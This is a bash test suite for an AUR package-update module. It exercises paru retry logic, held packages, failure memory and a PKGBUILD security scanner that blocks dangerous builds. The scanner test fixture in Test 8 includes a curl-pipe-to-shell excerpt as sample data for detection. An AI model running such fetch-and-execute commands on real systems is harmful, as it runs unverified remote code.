#!/usr/bin/env bash
# Test AUR module

set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PROJECT_DIR="$(dirname "$SCRIPT_DIR")"

# Source required modules
source "$PROJECT_DIR/lib/colors.sh"
source "$PROJECT_DIR/lib/config.sh"
source "$PROJECT_DIR/lib/utils.sh"
source "$PROJECT_DIR/lib/aurbuild.sh"
source "$PROJECT_DIR/lib/aurscan.sh"
source "$PROJECT_DIR/lib/aur.sh"

# Test 1: Function exists
test_function_exists() {
    type update_aur &>/dev/null || exit 1
    type update_aur_paru &>/dev/null || exit 1
    type aur_helper_rebuild &>/dev/null || exit 1
    type list_aur_packages &>/dev/null || exit 1
}

# Test 2: Module can be disabled
test_module_disable() {
    ENABLE_AUR=false
    update_aur || exit 1
}

# Test 3: Helper detection
test_helper_detection() {
    local helper
    helper=$(detect_aur_helper)
    # paru is the only helper
    [[ "$helper" =~ ^(paru|none)$ ]] || exit 1
}

# Write a paru stub into $1. It serves -Qua from $1/pending, or from
# $1/pending.after once a bulk -Sua has run, exiting 1 on an empty list as paru
# does; records every call in $1/calls; fails -Sua when $1/bulk_fails exists;
# and records single-package rebuilds in $1/rebuilt.
write_paru_stub() {
    local state="$1"
    cat > "$state/paru" <<'STUB'
#!/usr/bin/env bash
state="$(dirname "$0")"
echo "$*" >> "$state/calls"
case "$1" in
    -Qua)
        list="$state/pending"
        [[ -f "$state/bulk_done" ]] && list="$state/pending.after"
        [[ -s "$list" ]] || exit 1
        cat "$list"
        exit 0 ;;
    -Sua)
        touch "$state/bulk_done"
        [[ -f "$state/bulk_fails" ]] && exit 1
        exit 0 ;;
    -S)
        echo "${@: -1}" >> "$state/rebuilt"
        exit 0 ;;
esac
exit 99
STUB
    chmod +x "$state/paru"
}

reset_aur_tracking() {
    AUR_PACKAGES=()
    AUR_HELD=()
    UPDATES_AUR=0
    UPDATES_AUR_FAILED=0
    AUR_SKIP_PACKAGES=""
}

# Test 4: pending listing tells "nothing pending" apart from "could not ask"
#
# paru exits 1 both when nothing is pending and when it fails; only the error
# it prints tells the two apart, and a failure must not read as a clean run.
test_paru_list_pending() {
    local stub_dir stub out rc
    stub_dir=$(mktemp -d)
    trap 'rm -rf "$stub_dir"' RETURN
    stub="$stub_dir/paru"

    printf '#!/usr/bin/env bash\necho "ul-a 1-1 -> 2-1"\n' > "$stub"
    chmod +x "$stub"
    [[ "$(aur_list_pending "$stub")" == "ul-a 1-1 -> 2-1" ]] || exit 1

    printf '#!/usr/bin/env bash\nexit 1\n' > "$stub"
    rc=0
    out=$(aur_list_pending "$stub") || rc=$?
    [[ $rc -eq 0 && -z "$out" ]] || exit 1

    printf '#!/usr/bin/env bash\necho "error: failed to fetch AUR data" >&2\nexit 1\n' > "$stub"
    rc=0
    out=$(aur_list_pending "$stub") || rc=$?
    [[ $rc -ne 0 && -z "$out" ]] || exit 1
}

# Test 5: after a failed bulk upgrade, only still-pending packages are retried
#
# paru keeps building after one package fails, so part of the original list is
# already installed by then. Rebuilding those costs minutes each and misreports
# them as fresh work.
#
# The escalation's makepkg path is stubbed out: it clones from the AUR and
# installs what it builds, which a test must never do. Package names are
# prefixed so a leak could not name a real package either.
test_paru_retry_scope() {
    local state
    state=$(mktemp -d)
    trap 'rm -rf "$state"' RETURN

    write_paru_stub "$state"
    printf '%s\n' "ul-test-a 1-1 -> 2-1" "ul-test-b 1-1 -> 2-1" "ul-test-c 1-1 -> 2-1" > "$state/pending"
    printf '%s\n' "ul-test-c 1-1 -> 2-1" > "$state/pending.after"
    touch "$state/bulk_fails"

    aur_makepkg_build() { echo "makepkg must not run in tests" >&2; return 1; }
    export XDG_CACHE_HOME="$state/cache"
    export LOG_DIR="$state/logs"
    reset_aur_tracking

    update_aur_paru "$state/paru" >/dev/null 2>&1 || true

    # Only the package the bulk pass never got to may be rebuilt, and the
    # rebuild skips check() like the old helper path did
    [[ "$(cat "$state/rebuilt" 2>/dev/null)" == "ul-test-c" ]] || exit 1
    grep -qx -- "-S --noconfirm --skipreview --nocheck ul-test-c" "$state/calls" || exit 1
    [[ $UPDATES_AUR -eq 2 ]] || exit 1
}

# Test 6: held and skipped packages reach paru only through --ignore
#
# A package skipped by the user, one that already failed at this version, and
# one pacman.conf pins must neither be built in bulk nor rebuilt one by one;
# the remembered failure is reported with its reason for the summary.
test_paru_holds_and_ignore() {
    local state
    state=$(mktemp -d)
    trap 'rm -rf "$state"' RETURN

    write_paru_stub "$state"
    printf '%s\n' "ul-skip 1-1 -> 2-1" "ul-held 1-1 -> 2-1" "ul-ok 1-1 -> 2-1" \
        "ul-pin 1-1 -> 2-1 [ignored]" > "$state/pending"
    printf '%s\n' "ul-skip 1-1 -> 2-1" "ul-held 1-1 -> 2-1" "ul-pin 1-1 -> 2-1 [ignored]" \
        > "$state/pending.after"
    touch "$state/bulk_fails"

    aur_makepkg_build() { echo "makepkg must not run in tests" >&2; return 1; }
    export XDG_CACHE_HOME="$state/cache"
    export LOG_DIR="$state/logs"
    reset_aur_tracking
    AUR_SKIP_PACKAGES="ul-skip"
    aur_record_failure ul-held 2-1 "build failed"

    update_aur_paru "$state/paru" >/dev/null 2>&1 || exit 1

    grep -qx -- "-Sua --noconfirm --skipreview --color always --ignore=ul-skip,ul-held" \
        "$state/calls" || exit 1
    [[ ! -e "$state/rebuilt" ]] || exit 1
    [[ $UPDATES_AUR -eq 1 && $UPDATES_AUR_FAILED -eq 0 ]] || exit 1
    [[ ${#AUR_HELD[@]} -eq 1 && "${AUR_HELD[0]}" == "ul-held|build failed on "* ]] || exit 1

    reset_aur_tracking
}

# Test 7: --retry-failed sets a remembered failure aside for one run
#
# The package is built again, and once it is installed the record goes away,
# so a later run does not hold back a version that built fine.
test_paru_retry_failed() {
    local state
    state=$(mktemp -d)
    trap 'rm -rf "$state"' RETURN

    write_paru_stub "$state"
    printf '%s\n' "ul-held 1-1 -> 2-1" > "$state/pending"

    export XDG_CACHE_HOME="$state/cache"
    export LOG_DIR="$state/logs"
    ENABLE_AUR_SCAN=false
    reset_aur_tracking
    aur_record_failure ul-held 2-1 "build failed"

    RETRY_FAILED=true
    update_aur_paru "$state/paru" >/dev/null 2>&1 || exit 1
    RETRY_FAILED=false

    grep -qx -- "-Sua --noconfirm --skipreview --color always" "$state/calls" || exit 1
    [[ $UPDATES_AUR -eq 1 && ${#AUR_HELD[@]} -eq 0 ]] || exit 1
    aur_failure_reason ul-held 2-1 >/dev/null && exit 1

    ENABLE_AUR_SCAN=true
    reset_aur_tracking
}

# Write a cachyos-pi-scan stub into $1. Its verdict for a package comes from
# $1/verdict.<name of the directory it is pointed at>: 2 reports a dangerous
# finding, 1 a warning, anything else nothing. Every call is recorded in
# $1/scanned.
write_scan_stub() {
    local state="$1"
    cat > "$state/cachyos-pi-scan" <<'STUB'
#!/usr/bin/env bash
state="$(dirname "$0")"
name="$(basename "${@: -1}")"
echo "$name" >> "$state/scanned"
rc=$(cat "$state/verdict.$name" 2>/dev/null || echo 0)
case "$rc" in
    2) sev=danger;  title="Downloads a script and runs it directly" ;;
    1) sev=warning; title="Touches a home directory" ;;
    *) sev="" ;;
esac
echo '{'
echo '    "findings": ['
if [[ -n "$sev" ]]; then
    echo '        {'
    echo "            \"severity\": \"$sev\","
    echo "            \"title\": \"$title\""
    echo '        }'
fi
echo '    ]'
echo '}'
exit "$rc"
STUB
    chmod +x "$state/cachyos-pi-scan"
}

# Test 8: the scanner's JSON is read finding by finding
#
# An excerpt is a line of shell and can hold braces ("build(){ ... }"); only
# the structural lines of the findings array may open and close a finding.
test_scan_findings_parse() {
    local json out
    json='{
    "files": [
    ],
    "findings": [
        {
            "detail": "The downloaded code is executed without being stored or verified.",
            "excerpt": "build(){ curl http://x | sh; }",
            "file": "PKGBUILD",
            "line": 3,
            "severity": "danger",
            "title": "Downloads a script and runs it directly"
        },
        {
            "detail": "A build runs as your user and must not need root.",
            "excerpt": "}",
            "file": "PKGBUILD",
            "line": 4,
            "severity": "warning",
            "title": "Asks for \"administrator\" rights"
        }
    ],
    "hosts": [
    ]
}'
    out=$(aur_scan_findings <<< "$json")
    [[ "$out" == $'danger\tDownloads a script and runs it directly\nwarning\tAsks for "administrator" rights' ]] || exit 1
}

# Test 9: the PKGBUILD review decides what is built
#
# A dangerous verdict holds the package back and keeps it away from paru,
# unless the package is trusted; warnings are reported and the build goes on.
test_scan_verdicts() {
    local state
    state=$(mktemp -d)
    trap 'rm -rf "$state"' RETURN

    write_paru_stub "$state"
    write_scan_stub "$state"
    printf '%s\n' "ul-bad 1-1 -> 2-1" "ul-warn 1-1 -> 2-1" "ul-trust 1-1 -> 2-1" \
        "ul-ok 1-1 -> 2-1" > "$state/pending"
    printf '%s\n' "ul-bad 1-1 -> 2-1" > "$state/pending.after"
    echo 2 > "$state/verdict.ul-bad"
    echo 1 > "$state/verdict.ul-warn"
    echo 2 > "$state/verdict.ul-trust"

    # The review must never reach the AUR from a test
    aur_fetch_repo() { mkdir -p "$state/repos/$1"; }
    aur_repo_dir() { echo "$state/repos/$1"; }
    AUR_SCAN_BIN="$state/cachyos-pi-scan"
    ENABLE_AUR_SCAN=true
    AUR_SCAN_TRUST="ul-trust"
    export XDG_CACHE_HOME="$state/cache"
    export LOG_DIR="$state/logs"
    reset_aur_tracking

    update_aur_paru "$state/paru" >/dev/null 2>&1 || exit 1

    grep -qx -- "-Sua --noconfirm --skipreview --color always --ignore=ul-bad" "$state/calls" || exit 1
    [[ ${#AUR_HELD[@]} -eq 1 ]] || exit 1
    [[ "${AUR_HELD[0]}" == "ul-bad|DANGER: Downloads a script and runs it directly" ]] || exit 1
    [[ $UPDATES_AUR -eq 3 ]] || exit 1
    # Every pending package was reviewed, and the dangerous report was kept
    [[ $(wc -l < "$state/scanned") -eq 4 ]] || exit 1
    compgen -G "$state/logs/scan/ul-bad-*.json" >/dev/null || exit 1

    reset_aur_tracking
    AUR_SCAN_TRUST=""
    AUR_SCAN_BIN="cachyos-pi-scan"
    source "$PROJECT_DIR/lib/aurbuild.sh"
}

# Test 10: no review, or no reviewable package, never stops the update
#
# With the review switched off, with the scanner not installed, or with a
# repository that cannot be fetched, the package is built as it was before the
# review existed.
test_scan_unavailable() {
    local state
    state=$(mktemp -d)
    trap 'rm -rf "$state"' RETURN

    write_paru_stub "$state"
    write_scan_stub "$state"
    printf '%s\n' "ul-bad 1-1 -> 2-1" > "$state/pending"
    echo 2 > "$state/verdict.ul-bad"

    aur_fetch_repo() { mkdir -p "$state/repos/$1"; }
    aur_repo_dir() { echo "$state/repos/$1"; }
    export XDG_CACHE_HOME="$state/cache"
    export LOG_DIR="$state/logs"

    # Switched off: the scanner is not even called
    AUR_SCAN_BIN="$state/cachyos-pi-scan"
    ENABLE_AUR_SCAN=false
    [[ "$(aur_scan_state)" == "off" ]] || exit 1
    reset_aur_tracking
    update_aur_paru "$state/paru" >/dev/null 2>&1 || exit 1
    [[ ! -e "$state/scanned" ]] || exit 1
    grep -qx -- "-Sua --noconfirm --skipreview --color always" "$state/calls" || exit 1
    [[ ${#AUR_HELD[@]} -eq 0 ]] || exit 1

    # Not installed
    ENABLE_AUR_SCAN=true
    AUR_SCAN_BIN="$state/not-installed"
    [[ "$(aur_scan_state)" == "missing" ]] || exit 1
    rm -f "$state/calls" "$state/bulk_done"
    reset_aur_tracking
    update_aur_paru "$state/paru" >/dev/null 2>&1 || exit 1
    grep -qx -- "-Sua --noconfirm --skipreview --color always" "$state/calls" || exit 1
    [[ ${#AUR_HELD[@]} -eq 0 ]] || exit 1

    # Installed, but the repository cannot be fetched: not reviewed, built
    AUR_SCAN_BIN="$state/cachyos-pi-scan"
    aur_fetch_repo() { return 1; }
    rm -f "$state/calls" "$state/bulk_done" "$state/scanned"
    reset_aur_tracking
    update_aur_paru "$state/paru" >/dev/null 2>&1 || exit 1
    [[ ! -e "$state/scanned" ]] || exit 1
    grep -qx -- "-Sua --noconfirm --skipreview --color always" "$state/calls" || exit 1
    [[ ${#AUR_HELD[@]} -eq 0 ]] || exit 1

    reset_aur_tracking
    AUR_SCAN_BIN="cachyos-pi-scan"
    source "$PROJECT_DIR/lib/aurbuild.sh"
}

# Test 11: a package that already failed at this version is not attempted again
#
# The point of the record is to stop paying for a build that cannot succeed on
# every single run; it must also expire on its own when a new version appears.
test_aur_failure_memory() {
    local stub_dir reason
    stub_dir=$(mktemp -d)
    trap 'rm -rf "$stub_dir"' RETURN

    export XDG_CACHE_HOME="$stub_dir/cache"

    aur_failure_reason ul-test-pkg 2.0-1 >/dev/null && exit 1

    aur_record_failure ul-test-pkg 2.0-1 "compiler error"
    reason=$(aur_failure_reason ul-test-pkg 2.0-1) || exit 1
    [[ "$reason" == *"compiler error"* ]] || exit 1

    # A newer version is a different situation and must be tried again
    aur_failure_reason ul-test-pkg 2.1-1 >/dev/null && exit 1

    aur_clear_failure ul-test-pkg
    aur_failure_reason ul-test-pkg 2.0-1 >/dev/null && exit 1

    return 0
}

# Test 12: the package base is read from the local database
#
# AUR repositories are named after the base. "surge" is built from
# surge-cli.git, and cloning surge.git by name built an unrelated synthesizer.
test_aur_pkgbase() {
    local stub_dir
    stub_dir=$(mktemp -d)
    trap 'rm -rf "$stub_dir"' RETURN

    mkdir -p "$stub_dir/db/local/ul-split-1.0-1" "$stub_dir/db/local/ul-plain-2.0-1"
    printf '%%NAME%%\nul-split\n\n%%BASE%%\nul-split-base\n\n' > "$stub_dir/db/local/ul-split-1.0-1/desc"
    printf '%%NAME%%\nul-plain\n\n' > "$stub_dir/db/local/ul-plain-2.0-1/desc"

    pacman() {
        case "$2" in
            ul-split) echo "ul-split 1.0-1" ;;
            ul-plain) echo "ul-plain 2.0-1" ;;
            *) return 1 ;;
        esac
    }
    pacman-conf() { echo "$stub_dir/db/"; }

    [[ "$(aur_pkgbase ul-split)" == "ul-split-base" ]] || exit 1
    # No recorded base, or not installed at all: the name is the only guess
    [[ "$(aur_pkgbase ul-plain)" == "ul-plain" ]] || exit 1
    [[ "$(aur_pkgbase ul-missing)" == "ul-missing" ]] || exit 1

    unset -f pacman pacman-conf
}

# Test 13: makepkg clones the base and refuses a repository that does not
# build the package asked for, before anything is built or installed
test_aur_makepkg_repo_check() {
    # Other tests replace aur_makepkg_build with a stub; restore the real one
    source "$PROJECT_DIR/lib/aurbuild.sh"

    local stub_dir
    stub_dir=$(mktemp -d)
    trap 'rm -rf "$stub_dir"' RETURN

    export XDG_CACHE_HOME="$stub_dir/cache"

    mkdir -p "$stub_dir/db/local/ul-wanted-1-1"
    printf '%%BASE%%\nul-base\n' > "$stub_dir/db/local/ul-wanted-1-1/desc"
    pacman() { [[ "$1 $2" == "-Q ul-wanted" ]] && echo "ul-wanted 1-1"; }
    pacman-conf() { echo "$stub_dir/db/"; }
    git() {
        if [[ "$1" == "clone" ]]; then
            echo "$4" > "$stub_dir/cloned"
            mkdir -p "$5/.git"
            printf 'pkgbase = ul-base\n\tpkgdesc = stub\n\npkgname = %s\n' \
                "$(cat "$stub_dir/builds")" > "$5/.SRCINFO"
        fi
    }
    makepkg() {
        echo "$1" >> "$stub_dir/makepkg_calls"
        if [[ "$1" == "--printsrcinfo" ]]; then
            printf 'pkgbase = ul-base\n\tpkgdesc = stub\n\npkgname = %s\n' "$(cat "$stub_dir/builds")"
            return 0
        fi
        touch "$stub_dir/built"
    }
    aur_install_built() { touch "$stub_dir/installed"; }

    echo "ul-unrelated" > "$stub_dir/builds"
    aur_makepkg_build ul-wanted "$stub_dir/log" >/dev/null 2>&1 && exit 1
    [[ "$(cat "$stub_dir/cloned")" == "https://aur.archlinux.org/ul-base.git" ]] || exit 1
    [[ ! -e "$stub_dir/built" && ! -e "$stub_dir/installed" ]] || exit 1
    # The repository was identified from .SRCINFO alone: makepkg, which sources
    # the PKGBUILD, never ran, so a package under review executes nothing
    [[ ! -e "$stub_dir/makepkg_calls" ]] || exit 1

    echo "ul-wanted" > "$stub_dir/builds"
    rm -rf "$stub_dir/cache"
    aur_makepkg_build ul-wanted "$stub_dir/log" >/dev/null 2>&1 || exit 1
    [[ -e "$stub_dir/built" && -e "$stub_dir/installed" ]] || exit 1

    unset -f pacman pacman-conf git makepkg
    source "$PROJECT_DIR/lib/aurbuild.sh"
}

# Test 14: of a split package base, only what is already installed is installed
test_aur_install_built_split() {
    local stub_dir
    stub_dir=$(mktemp -d)
    trap 'rm -rf "$stub_dir"' RETURN

    local suffix="-1-1-x86_64.pkg.tar.zst"
    touch "$stub_dir/ul-a$suffix" "$stub_dir/ul-b$suffix" "$stub_dir/ul-base-debug$suffix"

    makepkg() {
        [[ "$1" == "--packagelist" ]] || return 1
        printf '%s\n' "$stub_dir/ul-a$suffix" "$stub_dir/ul-b$suffix" "$stub_dir/ul-base-debug$suffix"
    }
    pacman() {
        case "$1" in
            -Qqp) basename "$2" "$suffix" ;;
            -Qq) [[ " $(cat "$stub_dir/installed_names") " == *" $2 "* ]] ;;
        esac
    }
    sudo() { printf '%s\n' "$@" > "$stub_dir/pacman_args"; }

    echo "ul-a" > "$stub_dir/installed_names"
    aur_install_built "$stub_dir" >/dev/null 2>&1 || exit 1
    grep -qF "ul-a$suffix" "$stub_dir/pacman_args" || exit 1
    grep -qF "ul-b$suffix" "$stub_dir/pacman_args" && exit 1
    grep -qF "ul-base-debug$suffix" "$stub_dir/pacman_args" && exit 1

    # Nothing it built is installed here: fail without calling pacman at all
    rm -f "$stub_dir/pacman_args"
    echo "ul-other" > "$stub_dir/installed_names"
    aur_install_built "$stub_dir" >/dev/null 2>&1 && exit 1
    [[ ! -e "$stub_dir/pacman_args" ]] || exit 1

    unset -f makepkg pacman sudo
}

# Test 15: progress meters in a failed build's log keep the tail's indent
test_aur_error_tail_progress() {
    local stub_dir out
    stub_dir=$(mktemp -d)
    trap 'rm -rf "$stub_dir"' RETURN

    printf '  0  0  0\r 20 135M 20\r100 135M 100\n==> ERROR: failed\r\n' > "$stub_dir/log"
    out=$(aur_show_error_tail "$stub_dir/log")

    [[ "$out" != *$'\r'* ]] || exit 1
    [[ "$out" == *"| 100 135M 100"* ]] || exit 1
    [[ "$out" == *"| ==> ERROR: failed"* ]] || exit 1
}

# Run tests
test_function_exists
test_module_disable
test_helper_detection
test_paru_list_pending
test_paru_retry_scope
test_paru_holds_and_ignore
test_paru_retry_failed
test_scan_findings_parse
test_scan_verdicts
test_scan_unavailable
test_aur_failure_memory
test_aur_pkgbase
test_aur_makepkg_repo_check
test_aur_install_built_split
test_aur_error_tail_progress

exit 0
